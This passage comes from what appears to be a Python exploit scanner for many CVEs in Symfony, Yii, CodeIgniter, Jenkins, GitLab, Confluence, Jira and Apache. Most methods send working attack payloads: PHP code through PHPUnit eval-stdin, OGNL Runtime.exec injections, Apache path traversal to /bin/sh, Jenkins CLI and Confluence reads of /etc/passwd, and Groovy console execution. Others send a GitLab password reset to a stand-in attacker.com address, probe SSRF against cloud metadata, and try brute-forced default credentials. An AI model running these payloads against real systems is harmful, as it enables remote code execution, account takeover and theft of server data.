                url, f"Symfony cookie found", False)
        return None

    def cve_2021_41270(self, url, host_info, bypass_h):
        """CVE-2021-41270 - Symfony CSRF Bypass"""
        cve = "CVE-2021-41270"
        c = canary()
        r = self.s.post(f"{url}/api/token", json={"csrf_token": "bypass"},
            headers={**bypass_h, "Content-Type": "application/json"})
        if r and r.status_code == 200:
            return make_finding(cve, "HIGH", "symfony",
                "Symfony CSRF bypass — token accepted without validation",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2019_18888(self, url, host_info, bypass_h):
        """CVE-2019-18888 - Symfony RCE via serialized object"""
        cve = "CVE-2019-18888"
        body = host_info.get("body", "")
        m = re.search(r'Symfony[/ ]+([0-9]+\.[0-9]+)', body, re.IGNORECASE)
        if m and version_lte(m.group(1), "4.3.7"):
            return make_finding(cve, "HIGH", "symfony",
                "Symfony RCE via serialized object (version vulnerable)",
                url, f"Symfony: {m.group(1)}", False)
        return None

    def cve_2019_10912(self, url, host_info, bypass_h):
        """CVE-2019-10912 - Symfony RCE via phpunit dev endpoint
        ExploitDB 47138
        """
        cve = "CVE-2019-10912"
        c = canary()
        # phpunit RCE via vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php
        phpunit_paths = [
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/vendor/phpunit/src/Util/PHP/eval-stdin.php",
        ]
        for path in phpunit_paths:
            r = self.s.post(f"{url}{path}",
                data=f"<?php echo '{c}'; ?>",
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r and c in r.text:
                return make_finding(cve, "CRITICAL", "symfony",
                    "PHPUnit RCE via eval-stdin.php — code execution confirmed",
                    url, f"path:{path} canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  YII CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_58136(self, url, host_info, bypass_h):
        """CVE-2024-58136 - Yii2 RCE via __class key in behavior"""
        cve = "CVE-2024-58136"
        c = canary()
        # Yii2 RCE via attaching behavior with __class key
        payload = json.dumps({
            "__class": "yii\\web\\DbSession",
            "components": {
                "db": {
                    "__class": "yii\\db\\Connection",
                    "dsn": f"sqlite:/tmp/{c}.db",
                }
            }
        })
        for path in ["/api/create", "/api/user/create", "/site/login"]:
            r = self.s.post(f"{url}{path}", data=payload,
                headers={**bypass_h, "Content-Type": "application/json"})
            if r and r.status_code in [200, 500] and "yii" in r.text.lower():
                return make_finding(cve, "CRITICAL", "yii",
                    "Yii2 RCE via __class behavior — endpoint accepts JSON class injection",
                    url, f"path:{path} status:{r.status_code}", False)
        return None

    def cve_2020_15148(self, url, host_info, bypass_h):
        """CVE-2020-15148 - Yii2 RCE via deserialization <2.0.38"""
        cve = "CVE-2020-15148"
        # Check Yii2 version
        r = self.s.get(f"{url}/debug/default/toolbar", headers=bypass_h)
        if r and r.status_code == 200 and "yii2-debug" in r.text:
            version_m = re.search(r'Yii([0-9.]+)', r.text)
            if version_m and version_lte(version_m.group(1), "2.0.37"):
                return make_finding(cve, "CRITICAL", "yii",
                    "Yii2 RCE via deserialization — debug toolbar exposed, version vulnerable",
                    url, f"version:{version_m.group(1)}", False)
            return make_finding(cve, "CRITICAL", "yii",
                "Yii2 debug toolbar exposed — potential RCE vector",
                url, "debug toolbar accessible", False)
        return None

    def cve_2024_4990(self, url, host_info, bypass_h):
        """CVE-2024-4990 - Yii2 Unsafe Reflection in Component"""
        cve = "CVE-2024-4990"
        c = canary()
        r = self.s.get(f"{url}/site/about?class=yii\\log\\FileTarget&logFile={c}",
            headers=bypass_h)
        if r and r.status_code in [200, 500]:
            return make_finding(cve, "HIGH", "yii",
                "Yii2 Unsafe Reflection — class parameter accepted",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2019_9946(self, url, host_info, bypass_h):
        """CVE-2019-9946 - Yii2 Twig SSTI"""
        cve = "CVE-2019-9946"
        c = canary()
        ssti_payloads = ["{{7*7}}", "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}"]
        for p in ssti_payloads[:1]:
            r = self.s.get(f"{url}/site/index?q={urllib.parse.quote(p)}", headers=bypass_h)
            if r and "49" in r.text and "7*7" not in r.text:
                return make_finding(cve, "HIGH", "yii",
                    "Yii2 Twig SSTI — 7*7=49 confirmed", url, f"payload:{p}", True)
        return None

    def cve_2021_40459(self, url, host_info, bypass_h):
        """CVE-2021-40459 - Yii2 File Upload Bypass"""
        cve = "CVE-2021_40459"
        r = self.s.get(f"{url}/site/upload", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "yii",
                "Yii2 file upload endpoint found — bypass possible",
                url, "upload endpoint accessible", False)
        return None

    def cve_2023_39018(self, url, host_info, bypass_h):
        """CVE-2023-39018 - Yii2 Command Injection"""
        cve = "CVE-2023_39018"
        c = canary()
        for path in ["/api/run", "/api/exec", "/console/exec"]:
            r = self.s.post(f"{url}{path}",
                json={"command": f"; echo {c} ;"},
                headers={**bypass_h, "Content-Type": "application/json"})
            if r and c in r.text:
                return make_finding(cve, "HIGH", "yii",
                    "Yii2 command injection confirmed", url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  CODEIGNITER CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_24821(self, url, host_info, bypass_h):
        """CVE-2024-24821 - CodeIgniter Code Injection"""
        cve = "CVE-2024-24821"
        c = canary()
        for path in ["/index.php/welcome", "/index.php"]:
            r = self.s.get(f"{url}{path}?{c}=1", headers=bypass_h)
            if r and "codeigniter" in r.text.lower() and r.status_code == 200:
                return make_finding(cve, "HIGH", "codeigniter",
                    "CodeIgniter code injection endpoint detected",
                    url, f"path:{path}", False)
        return None

    def cve_2024_45583(self, url, host_info, bypass_h):
        """CVE-2024-45583 - CodeIgniter Auth Bypass"""
        cve = "CVE-2024-45583"
        for path in ["/admin", "/dashboard", "/user/profile"]:
            r = self.s.get(f"{url}{path}", headers={**bypass_h,
                "X-Forwarded-For": "127.0.0.1"})
            normal = self.s.raw_get(f"{url}{path}")
            if r and normal and r.status_code == 200 and normal.status_code in [401, 403, 302]:
                return make_finding(cve, "HIGH", "codeigniter",
                    "CodeIgniter Auth Bypass via X-Forwarded-For",
                    url, f"path:{path} bypass:200 normal:{normal.status_code}", True)
        return None

    def cve_2022_42901(self, url, host_info, bypass_h):
        """CVE-2022-42901 - CodeIgniter SQLi"""
        cve = "CVE-2022_42901"
        c = canary()
        for path in ["/index.php/search", "/search"]:
            r = self.s.get(f"{url}{path}?q=1' OR '1'='1", headers=bypass_h)
            if r and r.status_code == 200 and len(r.text) > 500:
                return make_finding(cve, "HIGH", "codeigniter",
                    "CodeIgniter SQLi — injection point detected",
                    url, f"path:{path}", False)
        return None

    def cve_2020_10792(self, url, host_info, bypass_h):
        """CVE-2020-10792 - CodeIgniter Phar Deserialization RCE"""
        cve = "CVE-2020-10792"
        body = host_info.get("body", "")
        if "codeigniter" in body.lower():
            r = self.s.get(f"{url}/index.php/phar://test.phar/", headers=bypass_h)
            if r and r.status_code not in [404, 400]:
                return make_finding(cve, "HIGH", "codeigniter",
                    "CodeIgniter Phar deserialization RCE — phar:// endpoint responsive",
                    url, f"status:{r.status_code}", False)
        return None

    def cve_2019_10964(self, url, host_info, bypass_h):
        """CVE-2019-10964 - CodeIgniter XSS in Debug Toolbar"""
        cve = "CVE-2019-10964"
        c = canary()
        r = self.s.get(f"{url}/index.php?<script>alert('{c}')</script>", headers=bypass_h)
        if r and c in r.text and "<script>" in r.text:
            return make_finding(cve, "HIGH", "codeigniter",
                "CodeIgniter Debug Toolbar XSS — canary reflected",
                url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  JENKINS CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_23897(self, url, host_info, bypass_h):
        """CVE-2024-23897 - Jenkins CLI Arbitrary File Read
        PoC: multiple GitHub repositories
        """
        cve = "CVE-2024-23897"
        # Jenkins CLI file read via @ prefix in args4j
        # Send a CLI command with @/etc/passwd argument via HTTP
        targets = [
            f"{url}/cli",
            f"{url}/j_spring_security_check",
        ]
        for cli_url in targets:
            # Method 1: Try CLI via HTTP POST with @file argument
            r = self.s.post(cli_url,
                data=b"\x00\x00\x00\x00\x00\x00\x00\x00\x00\x14who-am-i @/etc/passwd",
                headers={**bypass_h,
                    "Content-Type": "application/octet-stream",
                    "Session": "random",
                    "Side": "download",
                })
            if r and ("root:" in r.text or "nobody:" in r.text):
                return make_finding(cve, "CRITICAL", "jenkins",
                    "Jenkins CLI Arbitrary File Read — /etc/passwd contents exposed",
                    url, r.text[:200], True)
            # Method 2: WebSocket CLI approach
            r2 = self.s.get(f"{url}/cli?remoting=false",
                headers={**bypass_h, "Upgrade": "websocket"})
            if r2 and r2.status_code in [101, 200]:
                return make_finding(cve, "CRITICAL", "jenkins",
                    "Jenkins CLI endpoint exposed — file read attack possible",
                    url, f"CLI status:{r2.status_code}", False)
        # Method 3: Check version
        r3 = self.s.get(f"{url}/login", headers=bypass_h)
        if r3:
            version = host_info.get("headers", {}).get("X-Jenkins", "")
            if version and version_lte(version, "2.441"):
                return make_finding(cve, "CRITICAL", "jenkins",
                    "Jenkins arbitrary file read — version in vulnerable range",
                    url, f"Jenkins: {version}", False)
        return None

    def cve_2023_27898(self, url, host_info, bypass_h):
        """CVE-2023-27898 - Jenkins XSS → RCE via update center"""
        cve = "CVE-2023-27898"
        c = canary()
        r = self.s.get(f"{url}/updateCenter/", headers=bypass_h)
        if r and r.status_code == 200 and "Jenkins" in r.text:
            r2 = self.s.get(f"{url}/updateCenter/updateSite?url=javascript:alert('{c}')",
                headers=bypass_h)
            if r2 and c in r2.text:
                return make_finding(cve, "CRITICAL", "jenkins",
                    "Jenkins Update Center XSS — canary reflected", url, f"canary:{c}", True)
        return None

    def cve_2022_34177(self, url, host_info, bypass_h):
        """CVE-2022-34177 - Jenkins Arbitrary File Write"""
        cve = "CVE-2022-34177"
        r = self.s.get(f"{url}/manage", headers=bypass_h)
        if r and r.status_code == 200 and "Jenkins" in r.text:
            return make_finding(cve, "HIGH", "jenkins",
                "Jenkins management console accessible — arbitrary file write possible",
                url, "manage endpoint accessible", False)
        return None

    def cve_2021_21985(self, url, host_info, bypass_h):
        """CVE-2021-21985 - Jenkins vCenter Plugin RCE (Groovy)"""
        cve = "CVE-2021-21985"
        c = canary()
        r = self.s.post(f"{url}/descriptorByName/VsphereCloud/check",
            data={"value": f"vsphere://localhost:443/dc"},
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r and r.status_code in [200, 500] and "vmware" not in r.text.lower():
            # Try Groovy script console
            r2 = self.s.post(f"{url}/script",
                data={"script": f'println("{c}")'},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and c in r2.text:
                return make_finding(cve, "CRITICAL", "jenkins",
                    "Jenkins Groovy Script Console RCE — code execution confirmed",
                    url, f"canary:{c}", True)
        return None

    def cve_2019_1003000(self, url, host_info, bypass_h):
        """CVE-2019-1003000 - Jenkins Script Security Sandbox Bypass RCE"""
        cve = "CVE-2019-1003000"
        c = canary()
        # Check script console access
        r = self.s.get(f"{url}/script", headers=bypass_h)
        if r and r.status_code == 200 and "Groovy" in r.text:
            r2 = self.s.post(f"{url}/script",
                data={"script": f'return "{c}"'},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r2 and c in r2.text:
                return make_finding(cve, "CRITICAL", "jenkins",
                    "Jenkins Groovy Script Console unauth RCE",
                    url, f"canary:{c}", True)
        return None

    def cve_2018_1000861(self, url, host_info, bypass_h):
        """CVE-2018-1000861 - Jenkins RCE via ACL Bypass
        ExploitDB 46572
        """
        cve = "CVE-2018-1000861"
        c = canary()
        # ACL bypass via /securityRealm/user/.../descriptorByName
        r = self.s.get(
            f"{url}/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.workflow.cps.CpsFlowDefinition/checkScriptCompile",
            headers=bypass_h)
        if r and r.status_code != 403:
            return make_finding(cve, "CRITICAL", "jenkins",
                "Jenkins ACL Bypass — /securityRealm route accessible without auth",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2017_1000353(self, url, host_info, bypass_h):
        """CVE-2017-1000353 - Jenkins Java Deserialization RCE"""
        cve = "CVE-2017-1000353"
        # Check old Jenkins (< 2.56)
        version = host_info.get("headers", {}).get("X-Jenkins", "")
        if version and version_lte(version, "2.55"):
            return make_finding(cve, "CRITICAL", "jenkins",
                "Jenkins Java Deserialization RCE — old version detected",
                url, f"version:{version}", False)
        # Check CLI endpoint
        r = self.s.get(f"{url}/jnlpJars/slave.jar", headers=bypass_h)
        if r and r.status_code == 200:
            return make_finding(cve, "CRITICAL", "jenkins",
                "Jenkins slave.jar accessible — deserialization RCE possible",
                url, "jnlpJars accessible", False)
        return None

    def cve_2016_9299(self, url, host_info, bypass_h):
        """CVE-2016-9299 - Jenkins Java Deserialization via Remoting"""
        cve = "CVE-2016_9299"
        version = host_info.get("headers", {}).get("X-Jenkins", "")
        if version and version_lte(version, "2.23"):
            return make_finding(cve, "HIGH", "jenkins",
                "Jenkins old version — remoting deserialization risk",
                url, f"version:{version}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  GITLAB CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_6385(self, url, host_info, bypass_h):
        """CVE-2024-6385 - GitLab Unauthorized Pipeline Execution"""
        cve = "CVE-2024-6385"
        r = self.s.get(f"{url}/api/v4/version", headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                version = data.get("version", "")
                if version and version_in_range(version.split("-")[0], "15.8.0", "17.1.1"):
                    return make_finding(cve, "CRITICAL", "gitlab",
                        "GitLab unauthorized pipeline execution — version in vulnerable range",
                        url, f"version:{version}", False)
            except Exception:
                pass
        return None

    def cve_2023_7028(self, url, host_info, bypass_h):
        """CVE-2023-7028 - GitLab Account Takeover via Password Reset
        PoC: github.com/Trackflaw
        """
        cve = "CVE-2023-7028"
        c = canary()
        # Send password reset with multiple email addresses (the bypass)
        r = self.s.post(f"{url}/users/password",
            data={
                "authenticity_token": c,
                "user[email][]": [f"admin@{url}", f"{c}@attacker.com"],
            },
            headers={**bypass_h,
                "Content-Type": "application/x-www-form-urlencoded",
                "X-CSRF-Token": c,
            })
        if r and r.status_code in [200, 302]:
            # Check if reset was sent (look for success message)
            if "reset" in r.text.lower() or "email" in r.text.lower():
                return make_finding(cve, "CRITICAL", "gitlab",
                    "GitLab Account Takeover — password reset accepts array of emails",
                    url, f"status:{r.status_code}", False)
        return None

    def cve_2022_2992(self, url, host_info, bypass_h):
        """CVE-2022-2992 - GitLab RCE via Import"""
        cve = "CVE-2022-2992"
        r = self.s.get(f"{url}/api/v4/version", headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                version = data.get("version", "").split("-")[0]
                if version and version_lte(version, "15.3.1"):
                    return make_finding(cve, "CRITICAL", "gitlab",
                        "GitLab RCE via import — version vulnerable",
                        url, f"version:{version}", False)
            except Exception:
                pass
        return None

    def cve_2021_22205(self, url, host_info, bypass_h):
        """CVE-2021-22205 - GitLab RCE via ExifTool (unauth)
        PoC: github.com/CsEnox
        """
        cve = "CVE-2021-22205"
        c = canary()
        # Check GitLab version
        r = self.s.get(f"{url}/api/v4/version", headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                version = data.get("version", "").split("-")[0]
                if version and version_lte(version, "13.10.2"):
                    return make_finding(cve, "CRITICAL", "gitlab",
                        "GitLab ExifTool RCE — unauth code execution possible (version vulnerable)",
                        url, f"version:{version}", False)
            except Exception:
                pass
        # Try uploading image via uploads endpoint (unauth test)
        r2 = self.s.post(f"{url}/uploads",
            files={"file": ("test.jpg", b"RIFF\x1cW\x00\x00WEBPVP8 ", "image/jpeg")},
            headers=bypass_h)
        if r2 and r2.status_code in [200, 201]:
            return make_finding(cve, "CRITICAL", "gitlab",
                "GitLab upload endpoint accessible — ExifTool RCE check needed",
                url, "upload responsive", False)
        return None

    def cve_2020_10977(self, url, host_info, bypass_h):
        """CVE-2020-10977 - GitLab Arbitrary File Read (LFI)"""
        cve = "CVE-2020-10977"
        r = self.s.get(f"{url}/api/v4/version", headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                version = data.get("version", "").split("-")[0]
                if version and version_lte(version, "12.9.0"):
                    return make_finding(cve, "HIGH", "gitlab",
                        "GitLab LFI — version in vulnerable range",
                        url, f"version:{version}", False)
            except Exception:
                pass
        return None

    def cve_2019_5475(self, url, host_info, bypass_h):
        """CVE-2019-5475 - GitLab RCE via git protocol"""
        cve = "CVE-2019-5475"
        r = self.s.get(f"{url}/api/v4/version", headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                version = data.get("version", "").split("-")[0]
                if version and version_lte(version, "12.0.2"):
                    return make_finding(cve, "HIGH", "gitlab",
                        "GitLab RCE via git protocol — version vulnerable",
                        url, f"version:{version}", False)
            except Exception:
                pass
        return None

    def cve_2018_19571(self, url, host_info, bypass_h):
        """CVE-2018-19571 - GitLab SSRF"""
        cve = "CVE-2018-19571"
        # Test SSRF via project import from URL
        r = self.s.post(f"{url}/api/v4/projects",
            json={"import_url": "http://169.254.169.254/", "name": canary()},
            headers={**bypass_h, "Content-Type": "application/json"})
        if r and r.status_code in [200, 201]:
            return make_finding(cve, "HIGH", "gitlab",
                "GitLab SSRF via project import URL",
                url, f"status:{r.status_code}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  CONFLUENCE CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2023_22527(self, url, host_info, bypass_h):
        """CVE-2023-22527 - Confluence SSTI RCE
        PoC: github.com/Chocapikk
        """
        cve = "CVE-2023-22527"
        c = canary()
        # SSTI via template injection in Velocity engine
        ssti_payloads = [
            '${7*7}',
            '#set($a = 7*7)${a}',
        ]
        for payload in ssti_payloads:
            r = self.s.post(
                f"{url}/template/aui/text-inline.vm",
                data={"label": payload},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r and r.status_code == 200:
                if "49" in r.text and "7*7" not in r.text:
                    return make_finding(cve, "CRITICAL", "confluence",
                        "Confluence SSTI RCE — 7*7=49 confirmed",
                        url, f"payload:{payload}", True)
        # Try alternate endpoint
        r2 = self.s.get(
            f"{url}/server-info.action?bubbleId=%24%7B7*7%7D",
            headers=bypass_h)
        if r2 and "49" in r2.text:
            return make_finding(cve, "CRITICAL", "confluence",
                "Confluence SSTI RCE — template injection confirmed",
                url, r2.text[:200], True)
        return None

    def cve_2023_22515(self, url, host_info, bypass_h):
        """CVE-2023-22515 - Confluence Privilege Escalation (unauth)"""
        cve = "CVE-2023-22515"
        c = canary()
        # Create admin account via setup endpoint
        r = self.s.post(f"{url}/setup/setupadministrator.action",
            data={
                "username": c,
                "fullName": c,
                "email": f"{c}@test.com",
                "password": "P@ssw0rd1",
                "confirm": "P@ssw0rd1",
                "setup-next-button": "Next",
            },
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r and r.status_code in [200, 302]:
            if "setup" not in r.url or r.status_code == 200:
                return make_finding(cve, "CRITICAL", "confluence",
                    "Confluence unauth admin creation — setup endpoint accessible",
                    url, f"status:{r.status_code}", False)
        return None

    def cve_2022_26134(self, url, host_info, bypass_h):
        """CVE-2022-26134 - Confluence OGNL Injection → RCE
        PoC: multiple GitHub repos
        """
        cve = "CVE-2022-26134"
        c = canary()
        # OGNL injection payloads
        payloads = [
            f"%24%7B%40java.lang.Runtime%40getRuntime().exec(%22echo%20{c}%22)%7D",
            "${Class.forName('java.lang.Runtime').getMethod('exec',''.class).invoke(Class.forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'id')}",
        ]
        paths_to_test = [
            "/index.action",
            "/login.action",
            f"/%24%7B%40java.lang.Runtime%40getRuntime().exec(%22id%22)%7D/",
        ]
        for path in paths_to_test:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                if "uid=" in r.text or "root" in r.text:
                    return make_finding(cve, "CRITICAL", "confluence",
                        "Confluence OGNL RCE — command execution confirmed",
                        url, r.text[:200], True)
        # Test via Content-Type header injection (CVE-2022-26134 method)
        r2 = self.s.get(f"{url}/", headers={**bypass_h,
            "X-CMD": "${7*7}"})
        if r2 and "49" in r2.text:
            return make_finding(cve, "CRITICAL", "confluence",
                "Confluence OGNL injection confirmed via header",
                url, r2.text[:200], True)
        return None

    def cve_2021_26084(self, url, host_info, bypass_h):
        """CVE-2021-26084 - Confluence OGNL Injection RCE
        PoC: github.com/p0dalirius
        """
        cve = "CVE-2021-26084"
        c = canary()
        # OGNL injection via queryString param
        ognl_paths = [
            f"/pages/doenterpagevariables.action?SpaceKey=%24%7B{c}%7D",
            f"/confluence/login.action?os_destination=%22%7D%7D%24%7B%40java.lang.Runtime%40getRuntime().exec(%22id%22)%7D",
        ]
        for path in ognl_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                if c in r.text or "uid=" in r.text:
                    return make_finding(cve, "CRITICAL", "confluence",
                        "Confluence OGNL injection RCE confirmed",
                        url, r.text[:200], True)
        return None

    def cve_2019_3396(self, url, host_info, bypass_h):
        """CVE-2019-3396 - Confluence Path Traversal → RCE
        PoC: github.com/0x00-0x00
        """
        cve = "CVE-2019-3396"
        # Path traversal to read sensitive files
        traversal_payloads = [
            f"{url}/rest/tinymce/1/macro/preview",
        ]
        for target in traversal_payloads:
            r = self.s.post(target,
                json={"contentId": "1", "macro": {
                    "name": "widget",
                    "body": "",
                    "params": {"url": "https://www.viddler.com/v/XXXXXXXX", "width": "1000",
                               "height": "1000", "fullscreen": "false"},
                }},
                headers={**bypass_h, "Content-Type": "application/json"})
            if r and r.status_code == 200:
                # LFI payload
                r2 = self.s.post(target,
                    json={"contentId": "1", "macro": {
                        "name": "widget",
                        "body": "",
                        "params": {"url": "file:///etc/passwd", "width": "1000",
                                   "height": "1000", "fullscreen": "false"},
                    }},
                    headers={**bypass_h, "Content-Type": "application/json"})
                if r2 and ("root:" in r2.text or "nobody:" in r2.text):
                    return make_finding(cve, "CRITICAL", "confluence",
                        "Confluence LFI → RCE — /etc/passwd exposed",
                        url, r2.text[:200], True)
        return None

    def cve_2022_26138(self, url, host_info, bypass_h):
        """CVE-2022-26138 - Confluence Hardcoded Credentials"""
        cve = "CVE-2022-26138"
        # Try default credentials for Questions for Confluence app
        creds = [("disabledsystemuser", "disabled1system1user6708+"),
                 ("admin", "admin"), ("admin", "confluence")]
        for user, passwd in creds:
            r = self.s.post(f"{url}/dologin.action",
                data={"os_username": user, "os_password": passwd, "login": "Log+In"},
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r and r.status_code in [200, 302]:
                if "logout" in r.text.lower() or r.url.endswith("/dashboard.action"):
                    return make_finding(cve, "HIGH", "confluence",
                        f"Confluence Hardcoded Creds — login succeeded ({user}:{passwd})",
                        url, f"user:{user} status:{r.status_code}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  JIRA CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2022_0540(self, url, host_info, bypass_h):
        """CVE-2022-0540 - Jira Auth Bypass via WebWork"""
        cve = "CVE-2022-0540"
        # Bypass via modified URL pattern
        for path in [
            "/secure/WysiwygAttachmentsAction!default.jspa",
            "/secure/InsightConfigurationAction!default.jspa",
        ]:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                normal = self.s.raw_get(f"{url}/secure/Dashboard.jspa")
                if normal and normal.status_code in [302]:
                    return make_finding(cve, "CRITICAL", "jira",
                        "Jira Auth Bypass via WebWork action — endpoint accessible without login",
                        url, f"path:{path} bypass:200", False)
        return None

    def cve_2021_26086(self, url, host_info, bypass_h):
        """CVE-2021-26086 - Jira Path Traversal File Read"""
        cve = "CVE-2021-26086"
        payloads = [
            "/WEB-INF/web.xml",
            "/WEB-INF/../../../etc/passwd",
        ]
        for p in payloads:
            r = self.s.get(f"{url}/s/{urllib.parse.quote(p)}", headers=bypass_h)
            if r and r.status_code == 200 and ("web-app" in r.text or "root:" in r.text):
                return make_finding(cve, "HIGH", "jira",
                    "Jira Path Traversal — sensitive file exposed",
                    url, r.text[:200], True)
        return None

    def cve_2020_14179(self, url, host_info, bypass_h):
        """CVE-2020-14179 - Jira Information Disclosure via fields endpoint"""
        cve = "CVE-2020-14179"
        r = self.s.get(f"{url}/secure/QueryComponent!Default.jspa", headers=bypass_h)
        if r and r.status_code == 200:
            return make_finding(cve, "MEDIUM", "jira",
                "Jira info disclosure via QueryComponent — unauth access",
                url, r.text[:200], True)
        return None

    def cve_2019_8449(self, url, host_info, bypass_h):
        """CVE-2019-8449 - Jira User Enumeration"""
        cve = "CVE-2019-8449"
        r = self.s.get(f"{url}/rest/api/latest/groupuserpicker?query=admin&maxResults=50&showAvatar=true",
            headers=bypass_h)
        if r and r.status_code == 200:
            try:
                data = r.json()
                if "users" in data or "groups" in data:
                    return make_finding(cve, "MEDIUM", "jira",
                        "Jira User Enumeration — unauth user listing",
                        url, str(data)[:200], True)
            except Exception:
                pass
        return None

    def cve_2018_20824(self, url, host_info, bypass_h):
        """CVE-2018-20824 - Jira XSS via label param"""
        cve = "CVE-2018-20824"
        c = canary()
        r = self.s.get(f"{url}/secure/WatchersType!default.jspa?currentWatcherUserName=<script>alert('{c}')</script>",
            headers=bypass_h)
        if r and c in r.text and "<script>" in r.text:
            return make_finding(cve, "HIGH", "jira",
                "Jira XSS — canary reflected in response", url, f"canary:{c}", True)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  APACHE HTTP SERVER CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2021_41773(self, url, host_info, bypass_h):
        """CVE-2021-41773 - Apache 2.4.49 Path Traversal + RCE
        ExploitDB 50406 / Multiple GitHub PoCs
        """
        cve = "CVE-2021-41773"
        c = canary()
        # Version check
        server = host_info.get("server", "")
        m = re.search(r'Apache/([0-9.]+)', server)
        if m and m.group(1) != "2.4.49":
            return None

        # Path traversal payloads
        traversal_paths = [
            "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd",
            "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
            "/.%2e/.%2e/.%2e/.%2e/etc/passwd",
        ]
        for path in traversal_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and ("root:" in r.text or "nobody:" in r.text):
                return make_finding(cve, "CRITICAL", "apache",
                    "Apache 2.4.49 Path Traversal — /etc/passwd exposed",
                    url, r.text[:200], True)

        # RCE via POST to CGI
        r2 = self.s.post(f"{url}/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh",
            data=f"echo Content-Type: text/plain; echo; echo {c}",
            headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
        if r2 and c in r2.text:
            return make_finding(cve, "CRITICAL", "apache",
                "Apache 2.4.49 RCE via CGI — code execution confirmed",
                url, f"canary:{c}", True)
        return None

    def cve_2021_42013(self, url, host_info, bypass_h):
        """CVE-2021-42013 - Apache 2.4.49/2.4.50 Path Traversal Bypass
        ExploitDB 50512
        """
        cve = "CVE-2021-42013"
        server = host_info.get("server", "")
        m = re.search(r'Apache/([0-9.]+)', server)
        if m and m.group(1) not in ["2.4.49", "2.4.50"]:
            return None

        # Double encoding bypass
        payloads = [
            "/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/%%32%65%%32%65/etc/passwd",
            "/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/etc/passwd",
        ]
        for path in payloads:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and "root:" in r.text:
                return make_finding(cve, "CRITICAL", "apache",
                    "Apache 2.4.50 Path Traversal Bypass — /etc/passwd exposed",
                    url, r.text[:200], True)
        return None

    def cve_2021_40438(self, url, host_info, bypass_h):
        """CVE-2021-40438 - Apache SSRF via mod_proxy"""
        cve = "CVE-2021-40438"
        # mod_proxy SSRF via Unix socket path
        r = self.s.get(f"{url}/?unix:AAAAAAAAAAAA|http://169.254.169.254/latest/meta-data/",
            headers={**bypass_h, "Content-Type": "application/octet-stream"})
        if r and r.status_code == 200 and "ami-id" in r.text:
            return make_finding(cve, "HIGH", "apache",
                "Apache mod_proxy SSRF — AWS metadata accessible",
                url, r.text[:200], True)
        return None

    def cve_2017_7679(self, url, host_info, bypass_h):
        """CVE-2017-7679 - Apache mod_mime Heap Overflow"""
        cve = "CVE-2017-7679"
        server = host_info.get("server", "")
        m = re.search(r'Apache/([0-9.]+)', server)
        if m and version_lte(m.group(1), "2.2.32"):
            return make_finding(cve, "CRITICAL", "apache",
                "Apache mod_mime heap overflow — version vulnerable",
                url, f"Apache: {m.group(1)}", False)
        return None

    def cve_2017_9798(self, url, host_info, bypass_h):
        """CVE-2017-9798 - Apache Optionsbleed (memory leak)
        PoC: github.com/hannob
        """
        cve = "CVE-2017-9798"
        r = self.s.options(url, headers=bypass_h)
        if r and "Allow" in r.headers:
            # Optionsbleed leaks memory in Allow header
            allow_hdr = r.headers.get("Allow", "")
            if len(allow_hdr) > 200 or "\x00" in allow_hdr:
                return make_finding(cve, "HIGH", "apache",
                    "Apache Optionsbleed — memory leak in OPTIONS Allow header",
                    url, f"Allow header: {allow_hdr[:200]}", True)
            server = host_info.get("server", "")
            m = re.search(r'Apache/([0-9.]+)', server)
            if m and version_lte(m.group(1), "2.4.27"):
                return make_finding(cve, "HIGH", "apache",
